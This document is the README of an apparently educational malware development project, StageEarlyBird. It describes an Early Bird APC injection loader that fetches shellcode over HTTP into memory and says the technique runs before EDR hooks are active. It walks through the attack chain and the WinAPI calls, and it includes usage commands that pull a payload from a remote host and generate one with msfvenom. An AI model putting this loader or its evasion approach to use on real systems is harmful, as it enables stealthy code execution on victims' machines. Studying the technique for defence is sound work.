# Stage & EarlyBird Injection

> Educational malware development project for research and learning purposes only.

---

## ⚠️ Disclaimer

This project is intended **strictly for educational and research purposes**. Use only in controlled lab environments with explicit authorization. The author is not responsible for any misuse or damage caused by this tool. Do not use against systems you do not own or have explicit permission to test.

---

## Description

Stage & EarlyBird Injection is a proof-of-concept tool that combines **payload staging** via HTTP with **Early Bird APC injection** to execute shellcode inside a remote process before its entry point runs.

---

## Attack Chain

```
1. Process Creation  → creates a target process in suspended state (Early Bird)

2. Payload Staging   → downloads the shellcode from a remote HTTP server
                       in chunks of 1024 bytes, assembled in memory

3. APC Injection     → writes the payload into the target process memory
                       queues it in the thread APC queue
                       resumes the thread → payload executes before entry point
```

---

## Features

- **Payload Staging** — shellcode is never stored on disk, downloaded directly into memory via `WinINet`
- **Early Bird APC Injection** — payload is queued in the APC queue of a suspended thread, executing before the process entry point runs
- **No shellcode on disk** — the payload lives only in memory during execution
- **Chunked download** — reads the remote payload in 1024-byte chunks using `InternetReadFile` with dynamic memory allocation via `LocalAlloc`/`LocalReAlloc`

---

## How It Works

### 1. Process Creation
Creates a target process in suspended state using `CreateProcessA` with `CREATE_SUSPENDED`. The process exists in memory but its code has not executed yet.

### 2. Payload Staging
Downloads the shellcode from a remote HTTP server using `WinINet`:
- `InternetOpenA` → opens an internet session
- `InternetOpenUrlA` → connects to the URL
- `InternetReadFile` → reads the payload in 1024-byte chunks
- `LocalAlloc`/`LocalReAlloc` → dynamically grows the buffer with each chunk

### 3. APC Injection (Early Bird)
- `VirtualAllocEx` → allocates memory in the target process
- `WriteProcessMemory` → writes the payload into that memory
- `VirtualProtectEx` → changes protection to `PAGE_EXECUTE_READWRITE`
- `QueueUserAPC` → queues the payload in the suspended thread APC queue
- `ResumeThread` → resumes the thread → APC executes before entry point

---

## Why Early Bird?

When the thread is resumed, Windows processes the APC queue **before** the process entry point runs. This means:

- EDR hooks are not yet active when the payload executes
- The thread entry point points to a legitimate process function
- No new thread is created with a suspicious entry point

---

## Requirements

- Windows 10/11 x64
- Visual Studio 2019 or later with **Desktop development with C++**
- A web server serving the raw shellcode (e.g. Python HTTP server)

---

## Building

1. Clone the repository
```bash
git clone https://github.com/0xgu1/StageEarlyBird.git
```

2. Open the `.sln` file in Visual Studio

3. Set configuration to `Debug` / `x64`

4. Build with `Ctrl + Shift + B`

---

## Usage

```
.\StageEarlyBird.exe <ProcessName> <URL>
```

**Example:**
```
.\StageEarlyBird.exe notepad.exe http://192.168.1.100/payload.bin
```

**Serve the payload from Kali:**
```bash
python3 -m http.server 80
```

**Generate a test payload:**
```bash
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o payload.bin
```

---

## WinAPIs Used

| API | Purpose |
|-----|---------|
| `CreateProcessA` | Create target process in suspended state |
| `InternetOpenA` | Open internet session |
| `InternetOpenUrlA` | Connect to payload URL |
| `InternetReadFile` | Read payload in chunks |
| `LocalAlloc` / `LocalReAlloc` | Dynamic buffer allocation |
| `VirtualAllocEx` | Allocate memory in target process |
| `WriteProcessMemory` | Write payload to target process |
| `VirtualProtectEx` | Change memory protection |
| `QueueUserAPC` | Queue payload in thread APC queue |
| `ResumeThread` | Resume suspended thread |

---

## References

- [QueueUserAPC - MSDN](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc)
- [CreateProcessA - MSDN](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa)
- [InternetOpenUrlA - MSDN](https://learn.microsoft.com/en-us/windows/win32/api/wininet/nf-wininet-internetopenurla)
- [Maldev Academy](https://maldevacademy.com)

---

## Author

**0xgu1** — learning malware development for defensive research purposes.
